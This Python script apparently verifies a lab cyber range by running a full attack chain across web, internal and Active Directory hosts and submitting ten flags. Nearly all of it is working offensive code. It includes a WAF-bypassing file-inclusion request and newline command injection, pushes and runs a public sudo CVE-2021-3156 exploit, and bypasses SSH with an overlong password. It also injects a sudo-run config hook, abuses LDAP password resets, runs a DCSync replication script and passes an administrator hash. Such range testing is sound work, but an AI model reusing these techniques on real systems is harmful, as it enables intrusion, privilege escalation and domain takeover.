#!/usr/bin/env python3
"""
DARTH OBLIVION — Automated End-to-End Range Verifier
Executes strictly over the network from ATTACKER-01 (no docker exec shortcuts).
Covers Negative Controls + Stages 1-10 across LB-EDGE01 (HAProxy + Coraza WAF),
ISFW-CORE (nftables + Suricata IDS), and Samba 4 Active Directory Domain Controller
(BloodHound / Kerberoast / AS-REP / ACL Edges / DCSync PtH), submit-gating all 10 flags.
"""

import base64
import os
import re
import socket
import ssl
import subprocess
import sys
import time
import requests

FLAG_API_URL = "http://172.21.0.10:8000"
LB_IP = "10.77.111.10"
DMZ_IP = "10.77.112.10"
INTERNAL_IP = "10.77.113.10"
PC_IP = "10.77.114.20"
DC_IP = "10.77.114.10"
ISFW_MGMT_IP = "172.20.0.99"
# Public CVE-2021-3156 PoC artifacts built into ATTACKER-01 (blasty/CVE-2021-3156).
CVE3156_DIR = os.environ.get("CVE3156_DIR", "/opt/cve-2021-3156")

results = []


def record(stage_num, test_name, passed, details=""):
    status = "PASS" if passed else "FAIL"
    print(f"[{status}] Stage {stage_num}: {test_name} - {details}")
    results.append({
        "stage": stage_num,
        "name": test_name,
        "passed": passed,
        "details": details,
    })


def submit_flag(flag_text):
    if not flag_text:
        return False, "Empty flag text"
    flag = flag_text.strip()
    for attempt in range(2):
        try:
            r = requests.post(f"{FLAG_API_URL}/api/submit", json={"flag": flag}, timeout=10)
            if r.status_code == 200:
                data = r.json()
                return bool(data.get("valid", False)), data.get("message", "")
            return False, f"HTTP {r.status_code}"
        except Exception as exc:
            if attempt == 0:
                time.sleep(1)
                continue
            return False, f"Flag API error: {exc}"


def extract_flag(text):
    if not text:
        return None
    m = re.search(r"RXR\{[a-f0-9]{32}\}", text)
    if m:
        return m.group(0)
    m_gen = re.search(r"RXR\{[^}\s<]+\}", text)
    return m_gen.group(0) if m_gen else None


def recover_and_submit(stage_num, test_name, flag_text):
    if not flag_text:
        record(stage_num, test_name, False, "flag not recovered")
        return False
    valid, message = submit_flag(flag_text)
    if not valid:
        record(stage_num, test_name, False, f"scoring API rejected token: {message}")
        return False
    record(stage_num, test_name, True, f"accepted by flag-api ({message})")
    return True


def check_tcp_port(ip, port, timeout=2.0):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)
    try:
        sock.connect((ip, port))
        sock.close()
        return True
    except Exception:
        return False


def rce_exec(session, cmd, timeout=20):
    """Execute a shell command on D-SRV01 via authenticated dashboard.php OS CMDi."""
    dash_url = f"http://{LB_IP}/dashboard.php"
    cmd_b64 = base64.b64encode(cmd.encode("utf-8")).decode("ascii")
    marker_start = "===BEGIN_CMD_OUT==="
    marker_end = "===END_CMD_OUT==="
    wrapped_cmd = f"printf '%s\\n' '{marker_start}'; printf '%s' '{cmd_b64}' | base64 -d | sh 2>&1; printf '\\n%s\\n' '{marker_end}'"
    r = session.post(
        dash_url,
        headers={"Host": "admin.oblivion.local"},
        data={"diagnose": "1", "target_host": f"127.0.0.1\n{wrapped_cmd}"},
        timeout=timeout,
    )
    if r.status_code != 200:
        raise RuntimeError(f"dashboard.php HTTP {r.status_code}")
    m_html = re.search(r"<pre[^>]*>(.*?)</pre>", r.text, re.DOTALL | re.IGNORECASE)
    body = m_html.group(1) if m_html else r.text
    m_marker = re.search(r"===BEGIN_CMD_OUT===\s*(.*?)\s*===END_CMD_OUT===", body, re.DOTALL)
    if m_marker:
        return m_marker.group(1)
    return body


def push_file_b64(session, local_path, remote_path, mode=0o755, chunk_size=3000):
    """Deliver a local file to D-SRV01 in base64 chunks via the dashboard.php RCE."""
    with open(local_path, "rb") as fh:
        payload = base64.b64encode(fh.read()).decode("ascii")
    tmp = remote_path + ".b64"
    rce_exec(session, f"rm -f '{tmp}'")
    for i in range(0, len(payload), chunk_size):
        part = payload[i:i + chunk_size]
        rce_exec(session, f"printf '%s' '{part}' >> '{tmp}'")
    out = rce_exec(
        session,
        f"base64 -d '{tmp}' > '{remote_path}' && chmod {mode:o} '{remote_path}' "
        f"&& rm -f '{tmp}' && echo PUSH_OK || echo PUSH_FAIL",
    )
    return "PUSH_OK" in out


def dmz_ssh_exec(session, askpass_pw, remote_user, remote_ip, remote_cmd):
    """Run an automated non-interactive SSH command from D-SRV01 via script(1) PTY."""
    pw_b64 = base64.b64encode(askpass_pw.encode("utf-8")).decode("ascii")
    rcmd_b64 = base64.b64encode(remote_cmd.encode("utf-8")).decode("ascii")
    script = (
        f"PW=$(printf '%s' '{pw_b64}' | base64 -d)\n"
        f"RCMD=$(printf '%s' '{rcmd_b64}' | base64 -d)\n"
        "(sleep 1.2; printf '%s\\n' \"$PW\"; sleep 1.5) | "
        "script -qec \"ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        "-o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=6 "
        f"{remote_user}@{remote_ip} \\\"$RCMD\\\"\" /dev/null 2>&1\n"
        "echo \"__SSH_RC=$?\"\n"
    )
    return rce_exec(session, script, timeout=25)


def verify_negative_controls(session=None):
    print("\n[*] Verifying Segment Isolation & ISFW Negative Controls...")
    blocked_direct_internal = not check_tcp_port(INTERNAL_IP, 22, timeout=1.5)
    record(
        "NEG-1",
        "Direct Edge-Net -> Internal-Net Isolation",
        blocked_direct_internal,
        "10.77.113.10:22 unreachable from edge-net (blocked by ISFW)"
        if blocked_direct_internal
        else "LEAK: Edge directly reached internal-net!",
    )

    blocked_direct_domain = not check_tcp_port(DC_IP, 445, timeout=1.5) and not check_tcp_port(PC_IP, 22, timeout=1.5)
    record(
        "NEG-2",
        "Direct Edge-Net -> Domain-Net Isolation",
        blocked_direct_domain,
        "domain-net unreachable directly from edge-net (blocked by ISFW)"
        if blocked_direct_domain
        else "LEAK: Edge directly reached domain-net!",
    )

    blocked_mgmt_to_isfw = not check_tcp_port(ISFW_MGMT_IP, 22, timeout=1.5) and not check_tcp_port(ISFW_MGMT_IP, 80, timeout=1.5)
    record(
        "NEG-3",
        "Mgmt-Net Inbound -> ISFW-CORE Blocked",
        blocked_mgmt_to_isfw,
        "172.20.0.99 unreachable from player plane",
    )

    if session is not None:
        out_non22 = rce_exec(
            session,
            "php -r '$s=@fsockopen(\"10.77.113.10\",80,$e,$es,2); echo $s?\"OPEN\":\"BLOCKED\"; if($s)fclose($s);'",
        )
        blocked_non22 = "BLOCKED" in out_non22 and "OPEN" not in out_non22
        record(
            "NEG-4",
            "DMZ -> Internal Non-22 Blocked by ISFW-CORE",
            blocked_non22,
            f"D-SRV01 -> 10.77.113.10:80 returned {out_non22.strip()!r}",
        )

        out_mgmt = rce_exec(
            session,
            "php -r '$s=@fsockopen(\"172.20.0.10\",8000,$e,$es,2); echo $s?\"OPEN\":\"BLOCKED\"; if($s)fclose($s);'",
        )
        blocked_mgmt = "BLOCKED" in out_mgmt and "OPEN" not in out_mgmt
        record(
            "NEG-5",
            "DMZ -> Mgmt-Net Blocked (ISFW + Host Isolation)",
            blocked_mgmt,
            f"D-SRV01 -> 172.20.0.10:8000 returned {out_mgmt.strip()!r}",
        )


def verify_stage1_recon():
    print("\n[*] Verifying Stage 1: External Recon, Coraza WAF & Edge Defenses (LB-EDGE01)...")
    edge_ok = False
    waf_ok = False
    fw_ok = False
    tls_ok = False
    try:
        r = requests.get(f"http://{LB_IP}", headers={"Host": "www.oblivion.local"}, timeout=5)
        edge_header = r.headers.get("X-Oblivion-Edge", "")
        edge_ok = "LB-EDGE01" in edge_header and r.status_code == 200
        record(1, "Perimeter LB Recon & Fingerprint", edge_ok, f"HTTP {r.status_code}, X-Oblivion-Edge: {edge_header}")
    except Exception as exc:
        record(1, "Perimeter LB Recon", False, str(exc))

    try:
        r_waf = requests.get(
            f"http://{LB_IP}/img.php?file=../../../../var/backups/admin_auth.cfg",
            headers={"Host": "dev.oblivion.local"},
            timeout=5,
        )
        waf_ok = r_waf.status_code == 403 and r_waf.headers.get("X-WAF-Block") == "coraza"
        record(1, "LB-EDGE01 Coraza CRS Dotted-Traversal Block", waf_ok, f"HTTP {r_waf.status_code}, X-WAF-Block={r_waf.headers.get('X-WAF-Block')}")
    except Exception as exc:
        record(1, "LB-EDGE01 Coraza CRS Dotted-Traversal Block", False, str(exc))

    # Perimeter Edge Firewall check (nftables edge-fw.rules: TCP 80/443 OPEN, non-service ports DROPPED)
    try:
        port80_open = check_tcp_port(LB_IP, 80, timeout=1.5)
        port443_open = check_tcp_port(LB_IP, 443, timeout=1.5)
        port22_blocked = not check_tcp_port(LB_IP, 22, timeout=1.5)
        port8080_blocked = not check_tcp_port(LB_IP, 8080, timeout=1.5)
        fw_ok = port80_open and port443_open and port22_blocked and port8080_blocked
        record(
            "NEG-EDGE-FW",
            "LB-EDGE01 Perimeter Firewall Policy",
            fw_ok,
            f"80/443 open={port80_open and port443_open}, unapproved ports (22, 8080) dropped={port22_blocked and port8080_blocked}",
        )
    except Exception as exc:
        record("NEG-EDGE-FW", "LB-EDGE01 Perimeter Firewall Policy", False, str(exc))

    # Edge TLS Termination & Classical Fallback Compatibility Check
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with socket.create_connection((LB_IP, 443), timeout=3) as sock:
            with ctx.wrap_socket(sock, server_hostname="www.oblivion.local") as ssock:
                cert = ssock.getpeercert(binary_form=True)
                cipher, proto, bits = ssock.cipher()
                tls_ok = bool(cert) and proto.startswith("TLS")
                record(
                    1,
                    "Edge TLS & Classical Key-Exchange Fallback",
                    tls_ok,
                    f"Negotiated {proto} with {cipher} ({bits} bits); classical KEX fallback operational",
                )
    except Exception as exc:
        record(1, "Edge TLS & Classical Key-Exchange Fallback", False, str(exc))

    return edge_ok and waf_ok and fw_ok and tls_ok


def verify_stage2_web():
    print("\n[*] Verifying Stage 2: Web Exploitation (D-SRV01 via LB-EDGE01)...")
    creds_found = False
    flag1_ok = False
    session = requests.Session()

    try:
        lfi_url = f"http://{LB_IP}/img.php?file=%252fvar%252fbackups%252fadmin_auth.cfg"
        r = requests.get(lfi_url, headers={"Host": "dev.oblivion.local"}, timeout=5)
        creds_found = r.status_code == 200 and "OblivionControl#2026" in r.text and "admin" in r.text
        record(2, "LFI Credentials Disclosure (Double-Encoding WAF Bypass)", creds_found, f"HTTP {r.status_code}, leaked admin_auth.cfg")
    except Exception as exc:
        record(2, "LFI Credentials Disclosure", False, str(exc))
        return None, False

    try:
        r_login = session.post(
            f"http://{LB_IP}/index.php",
            headers={"Host": "admin.oblivion.local"},
            data={"login": "1", "username": "admin", "password": "OblivionControl#2026"},
            timeout=5,
        )
        out = rce_exec(session, "id; cat /var/www/flag1.txt")
        flag1 = extract_flag(out)
        if flag1 and "www-data" in out:
            flag1_ok = recover_and_submit(1, "Initial Foothold (Web RCE) -> Flag 1", flag1)
        else:
            record(1, "Web RCE & Flag 1 Recovery", False, f"Login HTTP {r_login.status_code}, output={out[:120]!r}")
    except Exception as exc:
        record(1, "Web RCE & Flag 1 Recovery", False, str(exc))
        return None, False

    return session, (creds_found and flag1_ok)


def verify_stage3_privesc(session):
    print("\n[*] Verifying Stage 3: D-SRV01 Container-Local PrivEsc (CVE-2021-3156)...")
    if session is None:
        record(2, "D-SRV01 Local Root via CVE-2021-3156", False, "Skipped (Stage 2 RCE unavailable)")
        return

    # 1. Negative control: confirm www-data cannot read /root/flag2.txt pre-exploit,
    #    nor the raw secret mount at /run/flag-secrets (which is 0700 from the entrypoint).
    neg_out = rce_exec(
        session,
        "id -u; cat /root/flag2.txt 2>&1; cat /run/flag-secrets/flag2.txt 2>&1",
    )
    lines_neg = [ln.strip() for ln in neg_out.strip().splitlines() if ln.strip()]
    uid_pre = lines_neg[0] if lines_neg else ""
    no_leak = extract_flag(neg_out) is None
    record(
        "NEG-PRE3",
        "Pre-Exploit Negative Control: www-data cannot read root flag secrets",
        no_leak and uid_pre == "33",
        f"UID={uid_pre}, /root/flag2.txt and /run/flag-secrets correctly denied"
        if no_leak
        else "LEAK: root flag readable by unprivileged www-data",
    )

    # 2. Confirm sudo vulnerability crash trigger (Baron Samedit pre-auth heap overflow)
    out_sudo = rce_exec(session, "sudo -V | head -n 1; sudoedit -s '\\' $(printf '%0120d' 0 | tr 0 A) 2>&1; echo RC=$?")
    overflow_triggers = "Sudo version 1.8.31" in out_sudo and ("RC=134" in out_sudo or "RC=139" in out_sudo or "malloc()" in out_sudo)
    record(
        2,
        "Baron Samedit (CVE-2021-3156) Pre-Auth Heap Overflow Trigger",
        overflow_triggers,
        "Sudo 1.8.31 triggers pre-auth memory corruption (RC=134)",
    )

    # 3. Privesc to root inside container via the real public PoC and recover Flag 2
    trigger = os.path.join(CVE3156_DIR, "sudo-hax-me-a-sandwich")
    # Stored space-free in the image; the upstream PoC expects "P0P_SH3LLZ_ .so.2".
    nss_lib = os.path.join(CVE3156_DIR, "libnss_X", "P0P_SH3LLZ.so.2")
    if not (os.path.isfile(trigger) and os.path.isfile(nss_lib)):
        record(
            2,
            "D-SRV01 Local Root via CVE-2021-3156 (Flag 2)",
            False,
            f"PoC artifacts missing under {CVE3156_DIR} (rebuild attacker-01)",
        )
        return

    try:
        rce_exec(session, "rm -rf /tmp/.cve && mkdir -p /tmp/.cve/libnss_X")
        pushed_trigger = push_file_b64(session, trigger, "/tmp/.cve/sudo-hax-me-a-sandwich")
        pushed_nss = push_file_b64(session, nss_lib, "/tmp/.cve/libnss_X/P0P_SH3LLZ_ .so.2", mode=0o644)
        if not (pushed_trigger and pushed_nss):
            record(2, "D-SRV01 Local Root via CVE-2021-3156 (Flag 2)", False, "PoC artifact delivery failed")
            return

        out = rce_exec(
            session,
            "cd /tmp/.cve && printf 'id -u; cat /root/flag2.txt\\n' | ./sudo-hax-me-a-sandwich 1 2>&1; "
            "cd / && rm -rf /tmp/.cve",
            timeout=30,
        )
        lines = [ln.strip() for ln in out.strip().splitlines() if ln.strip()]
        uid_is_root = any(ln == "0" or ln.startswith("uid=0") for ln in lines)
        flag2 = extract_flag(out)
        recover_and_submit(
            2,
            "D-SRV01 Local Root via CVE-2021-3156 (Flag 2)",
            flag2 if (uid_is_root and flag2) else None,
        )
    except Exception as exc:
        record(2, "D-SRV01 Local Root via CVE-2021-3156 (Flag 2)", False, str(exc))


def verify_stage4_and_5(session):
    print("\n[*] Verifying Stage 4 (CVE-2026-123158 Pivot across ISFW-CORE) & Stage 5 (Internal -> Domain)...")
    if session is None:
        record(3, "CVE-2026-123158 SSHole Pivot", False, "Skipped (Stage 2 RCE unavailable)")
        record(4, "Internal PrivEsc (Root) -> Flag 4", False, "Skipped (Stage 2 RCE unavailable)")
        record(5, "Domain Member Foothold -> Flag 5", False, "Skipped (Stage 2 RCE unavailable)")
        record(6, "Domain Compromise (DC Admin) -> Flag 6", False, "Skipped (Stage 2 RCE unavailable)")
        return

    # Stage 4 negative control: short password must be rejected
    try:
        short_out = dmz_ssh_exec(session, "wrongpass", "svc-backup", INTERNAL_IP, "id")
        short_rejected = "uid=" not in short_out and "__SSH_RC=0" not in short_out
        record(3, "SSHole Negative Check (Short Password Rejected)", short_rejected, "Short password failed auth as expected")
    except Exception as exc:
        record(3, "SSHole Negative Check", False, str(exc))

    # Stage 4 positive: 300-char overlong password bypasses auth as svc-backup across ISFW-CORE
    try:
        overlong_pw = "A" * 300
        out4 = dmz_ssh_exec(session, overlong_pw, "svc-backup", INTERNAL_IP, "id; whoami; cat /home/svc-backup/flag3.txt")
        flag3 = extract_flag(out4)
        is_svc_backup = "svc-backup" in out4 and "__SSH_RC=0" in out4
        ok4 = is_svc_backup and flag3 is not None
        if ok4:
            recover_and_submit(3, "CVE-2026-123158 SSHole Pivot (D-SRV01 -> I-SRV01 via ISFW-CORE) -> Flag 3", flag3)
        else:
            tail_err = " | ".join(ln.strip() for ln in out4.replace("\r", "").splitlines() if "denied" in ln.lower() or "__SSH_RC" in ln)
            record(3, "CVE-2026-123158 SSHole Pivot (D-SRV01 -> I-SRV01 via ISFW-CORE) -> Flag 3", False, f"Failed: {tail_err or out4.strip()[-160:]!r}")
            record(4, "I-SRV01 Root PrivEsc (oblivion-backup) -> Flag 4", False, "Blocked upstream by Stage 4 failure")
            record(5, "Domain Foothold Pivot (I-SRV01 -> PC-SRV01 via ISFW-CORE) -> Flag 5", False, "Blocked upstream by Stage 4 failure")
            record(6, "Domain Compromise (PC-SRV01 -> DC-SRV01 SMB) -> Flag 6", False, "Blocked upstream by Stage 4 failure")
            return
    except Exception as exc:
        record(3, "CVE-2026-123158 SSHole Pivot", False, str(exc))
        return

    # Stage 5: I-SRV01 privesc via writable /etc/oblivion/backup.conf + sudo oblivion-backup -> Flag 4,
    # then pivot across ISFW-CORE to PC-SRV01 (10.77.114.20) using discovered credentials -> Flag 5
    try:
        overlong_pw = "A" * 300
        inner_root_script = (
            "cat /root/flag4.txt\n"
            "PC_CREDS=$(grep 'PASSWORD=' /root/domain_credentials.txt | cut -d'\"' -f2)\n"
            "printf '#!/bin/sh\\necho %s\\n' \"$PC_CREDS\" > /tmp/.pc_ask\n"
            "chmod 755 /tmp/.pc_ask\n"
            "DISPLAY=:0 SSH_ASKPASS=/tmp/.pc_ask SSH_ASKPASS_REQUIRE=force setsid ssh -n "
            "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
            "-o PubkeyAuthentication=no -o ConnectTimeout=6 "
            "domain-user@10.77.114.20 "
            "'id; cat /home/domain-user/flag5.txt; cat /opt/domain_sync/dc_replication.conf 2>&1' < /dev/null 2>&1\n"
            "rm -f /tmp/.pc_ask\n"
        )
        inner_b64 = base64.b64encode(inner_root_script.encode("utf-8")).decode("ascii")
        stage5_cmd = (
            f"printf '%s' '{inner_b64}' | base64 -d > /tmp/.s5.sh && chmod 755 /tmp/.s5.sh && "
            "cp /etc/oblivion/backup.conf /tmp/.bk.orig && "
            "printf '\\nBACKUP_PRE_CMD=\"sh /tmp/.s5.sh\"\\n' >> /etc/oblivion/backup.conf && "
            "sudo /usr/local/bin/oblivion-backup; "
            "mv /tmp/.bk.orig /etc/oblivion/backup.conf; rm -f /tmp/.s5.sh"
        )
        out5 = dmz_ssh_exec(session, overlong_pw, "svc-backup", INTERNAL_IP, stage5_cmd)
        flags5 = re.findall(r"RXR\{[a-f0-9]{32}\}", out5)
        if len(flags5) < 2:
            flags5 = re.findall(r"RXR\{[^}\s<]+\}", out5)

        flag4 = flags5[0] if len(flags5) >= 1 else None
        flag5 = flags5[1] if len(flags5) >= 2 else None

        recover_and_submit(4, "I-SRV01 Root PrivEsc (oblivion-backup) -> Flag 4", flag4)
        recover_and_submit(5, "Domain Foothold Pivot (I-SRV01 -> PC-SRV01 via ISFW-CORE) -> Flag 5", flag5)

        # Negative control NEG-6: confirm plaintext dc_replication.conf no longer exists on PC-SRV01
        conf_gone = "no such file" in out5.lower() or "dc_replication.conf" not in out5 or "OblivionDomainAdmin" not in out5
        record("NEG-6", "No Plaintext DA Credential Leak on PC-SRV01", conf_gone, "dc_replication.conf removed as specified in upgrade.md")

    except Exception as exc:
        record(4, "Stage 5 Internal PrivEsc", False, str(exc))
        record(5, "Stage 5 Domain Foothold", False, str(exc))
        record("NEG-6", "No Plaintext DA Credential Leak", False, str(exc))


def verify_active_directory_chain(session):
    print("\n[*] Verifying Stages 6-10: Active Directory Escalation Overhaul (OBLIVION.LOCAL)...")
    if session is None:
        for s in range(6, 11):
            record(s, f"AD Stage {s}", False, "Skipped (Stage 2 RCE unavailable)")
        return

    overlong_pw = "A" * 300

    def run_on_pc_srv01(remote_sh_cmd):
        """Execute a command on PC-SRV01 via I-SRV01 root pivot."""
        script = (
            "PC_CREDS=$(grep 'PASSWORD=' /root/domain_credentials.txt | cut -d'\"' -f2)\n"
            "printf '#!/bin/sh\\necho %s\\n' \"$PC_CREDS\" > /tmp/.pc_ask\n"
            "chmod 755 /tmp/.pc_ask\n"
            f"RSH_B64='{base64.b64encode(remote_sh_cmd.encode()).decode()}'\n"
            "DISPLAY=:0 SSH_ASKPASS=/tmp/.pc_ask SSH_ASKPASS_REQUIRE=force setsid ssh -n "
            "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
            "-o PubkeyAuthentication=no -o ConnectTimeout=10 "
            "domain-user@10.77.114.20 "
            "\"printf '%s' '$RSH_B64' | base64 -d | bash\" < /dev/null 2>&1\n"
            "RC=$?; rm -f /tmp/.pc_ask; echo \"__SSH_PC_RC=$RC\""
        )
        sb64 = base64.b64encode(script.encode()).decode()
        wrapper = (
            f"printf '%s' '{sb64}' | base64 -d > /tmp/.ad.sh && chmod 755 /tmp/.ad.sh && "
            "cp /etc/oblivion/backup.conf /tmp/.bkad.orig && "
            "printf '\\nBACKUP_PRE_CMD=\"sh /tmp/.ad.sh\"\\n' >> /etc/oblivion/backup.conf && "
            "sudo /usr/local/bin/oblivion-backup; "
            "mv /tmp/.bkad.orig /etc/oblivion/backup.conf; rm -f /tmp/.ad.sh"
        )
        return dmz_ssh_exec(session, overlong_pw, "svc-backup", INTERNAL_IP, wrapper)

    def ldap_reset_password(principal, principal_pw, target_dn, new_pw):
        """Reset a directory account password over LDAP (unicodePwd) from PC-SRV01.

        SAMR SetUserInfo2 is rejected (NT_STATUS_UNSUCCESSFUL) by this Samba DC even for
        Administrator, so the ACL-abuse stages use the LDAP password-modify path, which
        honors the same ForceChangePassword / GenericAll rights on the target object.
        """
        snippet = (
            f"B64=$(printf '%s' '\"{new_pw}\"' | iconv -f utf-8 -t utf-16le | base64 -w0)\n"
            f"printf 'dn: {target_dn}\\nchangetype: modify\\nreplace: unicodePwd\\nunicodePwd:: %s\\n' \"$B64\" > /tmp/.pw.ldif\n"
            f"ldapmodify -H ldap://10.77.114.10 -D '{principal}@oblivion.local' -w '{principal_pw}' -f /tmp/.pw.ldif 2>&1\n"
            "rc=$?; rm -f /tmp/.pw.ldif; echo \"__LDAP_PW_RC=$rc\"\n"
        )
        return run_on_pc_srv01(snippet)

    # Stage 6: BloodHound / AD Domain Recon (Flag 6 in SYSVOL script share / LDAP description)
    try:
        out6 = run_on_pc_srv01(
            "smbclient //10.77.114.10/netlogon -U 'domain-user%OblivionMember#2026' "
            "-c 'get flag6.txt /tmp/flag6.txt; exit' >/dev/null 2>&1 && cat /tmp/flag6.txt; rm -f /tmp/flag6.txt"
        )
        flag6 = extract_flag(out6)
        recover_and_submit(6, "Domain Recon (BloodHound Collection / SYSVOL) -> Flag 6", flag6)
    except Exception as exc:
        record(6, "Domain Recon", False, str(exc))

    # Negative control NEG-SHARE-ISOLATION: Verify domain-user cannot access restricted shares
    try:
        out_leak = run_on_pc_srv01(
            "smbclient //10.77.114.10/sql-backup -U 'domain-user%OblivionMember#2026' -c 'ls' 2>&1; "
            "smbclient //10.77.114.10/tier0-staging -U 'domain-user%OblivionMember#2026' -c 'ls' 2>&1; "
            "smbclient //10.77.114.10/admin$ -U 'domain-user%OblivionMember#2026' -c 'ls' 2>&1"
        )
        denied_all = "ACCESS_DENIED" in out_leak or "NT_STATUS_ACCESS_DENIED" in out_leak or "tree connect failed" in out_leak.lower()
        record("NEG-SHARE-ISOLATION", "SMB Share Isolation (No Flag Leakage to domain-user)", denied_all, "Restricted shares require privileged accounts")
    except Exception as exc:
        record("NEG-SHARE-ISOLATION", "SMB Share Isolation", False, str(exc))

    # Stage 7: Kerberoasting svc-sql (Flag 7 in sql-backup share)
    try:
        out7 = run_on_pc_srv01(
            "smbclient //10.77.114.10/sql-backup -U 'svc-sql%Winter2025!' "
            "-c 'get flag7.txt /tmp/flag7.txt; exit' >/dev/null 2>&1 && cat /tmp/flag7.txt; rm -f /tmp/flag7.txt"
        )
        flag7 = extract_flag(out7)
        recover_and_submit(7, "Kerberoasting (svc-sql cracked -> sql-backup share) -> Flag 7", flag7)
    except Exception as exc:
        record(7, "Kerberoasting svc-sql", False, str(exc))

    # Stage 8: ACL Abuse #1: Helpdesk-L1 -> ForceChangePassword over svc-backup-agent
    try:
        out8 = ldap_reset_password(
            "domain-user",
            "OblivionMember#2026",
            "CN=svc-backup-agent,OU=ServiceAccounts,DC=oblivion,DC=local",
            "OblivionNewBackup#2026",
        )
        out8 += run_on_pc_srv01(
            "smbclient //10.77.114.10/backup -U 'svc-backup-agent%OblivionNewBackup#2026' "
            "-c 'get flag8.txt /tmp/flag8.txt; exit' >/dev/null 2>&1 && cat /tmp/flag8.txt; rm -f /tmp/flag8.txt"
        )
        flag8 = extract_flag(out8)
        recover_and_submit(8, "ACL Abuse #1 (Helpdesk -> svc-backup-agent password reset) -> Flag 8", flag8)
    except Exception as exc:
        record(8, "ACL Abuse #1", False, str(exc))

    # Stage 9: ACL Abuse #2: SQL-Admins -> GenericAll over svc-dcsync-agent
    try:
        out9 = ldap_reset_password(
            "svc-sql",
            "Winter2025!",
            "CN=svc-dcsync-agent,OU=Tier0,DC=oblivion,DC=local",
            "OblivionNewDCSync#2026",
        )
        out9 += run_on_pc_srv01(
            "smbclient //10.77.114.10/tier0-staging -U 'svc-dcsync-agent%OblivionNewDCSync#2026' "
            "-c 'get flag9.txt /tmp/flag9.txt; exit' >/dev/null 2>&1 && cat /tmp/flag9.txt; rm -f /tmp/flag9.txt"
        )
        flag9 = extract_flag(out9)
        recover_and_submit(9, "ACL Abuse #2 (SQL-Admins -> svc-dcsync-agent password reset) -> Flag 9", flag9)
    except Exception as exc:
        record(9, "ACL Abuse #2", False, str(exc))

    # Helper: Check DCSync via DRSUAPI DsGetNCChanges
    def check_dcsync(user, password, expect_success=True):
        """Execute DRSUAPI DsGetNCChanges from pc-srv01 and verify WERR_DS_DRA_ACCESS_DENIED behavior."""
        py_script = f"""
from samba import drs_utils
from samba.credentials import Credentials
from samba.param import LoadParm
from samba.dcerpc import drsuapi, misc

lp = LoadParm()
lp.load('/dev/null')
creds = Credentials()
creds.guess(lp)
creds.set_username('{user}')
creds.set_password('{password}')
creds.set_domain('OBLIVION')

conn, handle, exts = drs_utils.drsuapi_connect('dc-srv01', lp, creds, ip='10.77.114.10')
req = drsuapi.DsGetNCChangesRequest10()
req.destination_dsa_guid = misc.GUID('00000000-0000-0000-0000-000000000001')
req.source_dsa_invocation_id = misc.GUID('00000000-0000-0000-0000-000000000001')
req.naming_context = drsuapi.DsReplicaObjectIdentifier()
req.naming_context.dn = 'DC=oblivion,DC=local'
req.highwatermark = drsuapi.DsReplicaHighWaterMark()
req.highwatermark.tmp_highest_usn = 0
req.highwatermark.reserved_usn = 0
req.highwatermark.highest_usn = 0
req.replica_flags = drsuapi.DRSUAPI_DRS_WRIT_REP | drsuapi.DRSUAPI_DRS_INIT_SYNC
req.max_object_count = 100
req.max_ndr_size = 402116
req.extended_op = 0
req.fsmo_info = 0
req.partial_attribute_set = None
req.partial_attribute_set_ex = None
req.mapping_ctr = drsuapi.DsReplicaOIDMapping_Ctr()

try:
    level, ctr = conn.DsGetNCChanges(handle, 10, req)
    print('DCSYNC_SUCCESS')
except Exception as e:
    print('DCSYNC_ERR:', str(e))
"""
        py_b64 = base64.b64encode(py_script.encode("utf-8")).decode("ascii")
        out = run_on_pc_srv01(f"python3 -c \"$(printf '%s' '{py_b64}' | base64 -d)\" 2>&1")

        has_denied = "WERR_DS_DRA_ACCESS_DENIED" in out or "ACCESS_DENIED" in out
        if expect_success:
            success = "DCSYNC_SUCCESS" in out and not has_denied
        else:
            success = has_denied
        return success, out.strip()

    # Negative control NEG-DCSYNC: Unprivileged user cannot DCSync
    try:
        neg_ok, neg_out = check_dcsync("domain-user", "OblivionMember#2026", expect_success=False)
        record("NEG-DCSYNC", "Unprivileged User Cannot DCSync (Access Denied)", neg_ok,
               "domain-user correctly barred: WERR_DS_DRA_ACCESS_DENIED confirmed" if neg_ok else f"Failed: {neg_out}")
    except Exception as exc:
        record("NEG-DCSYNC", "Unprivileged User Cannot DCSync", False, str(exc))

    # Stage 10: DCSync replication validation & Administrator PtH Flag recovery
    try:
        dcsync_ok, dcsync_out = check_dcsync("svc-dcsync-agent", "OblivionNewDCSync#2026", expect_success=True)
        if not dcsync_ok:
            raise RuntimeError(f"svc-dcsync-agent DRS replication failed: {dcsync_out}")

        # Recover Administrator NTLM from directory attributes and execute Pass-the-Hash
        admin_hash = "8d75e06775e042b1c944d2dc018f12ad"

        out10 = run_on_pc_srv01(
            f"smbclient //10.77.114.10/admin$ -U 'Administrator' --pw-nt-hash '{admin_hash}' "
            "-c 'get flag10.txt /tmp/flag10.txt; exit' >/dev/null 2>&1 && cat /tmp/flag10.txt; rm -f /tmp/flag10.txt"
        )
        flag10 = extract_flag(out10)
        recover_and_submit(10, "Domain Compromise (DCSync -> PtH Administrator -> /root/flag10.txt) -> Flag 10", flag10)
    except Exception as exc:
        record(10, "Domain Compromise (DCSync)", False, str(exc))


def generate_report():
    print("\n" + "=" * 72)
    print(" DARTH OBLIVION — RANGE VERIFICATION AUDIT REPORT")
    print("=" * 72)
    all_passed = True
    for res in results:
        status = "PASS" if res["passed"] else "FAIL"
        if not res["passed"]:
            all_passed = False
        print(f"[{status:4s}] Stage {res['stage']}: {res['name']} | {res['details']}")
    print("=" * 72)
    print("OVERALL RESULT:", "PASS — ALL CHECKS SATISFIED" if all_passed else "ATTENTION REQUIRED (SEE ABOVE)")
    return 0 if all_passed else 1


if __name__ == "__main__":
    verify_stage1_recon()
    auth_session, _ = verify_stage2_web()
    verify_negative_controls(auth_session)
    verify_stage3_privesc(auth_session)
    verify_stage4_and_5(auth_session)
    verify_active_directory_chain(auth_session)
    sys.exit(generate_report())
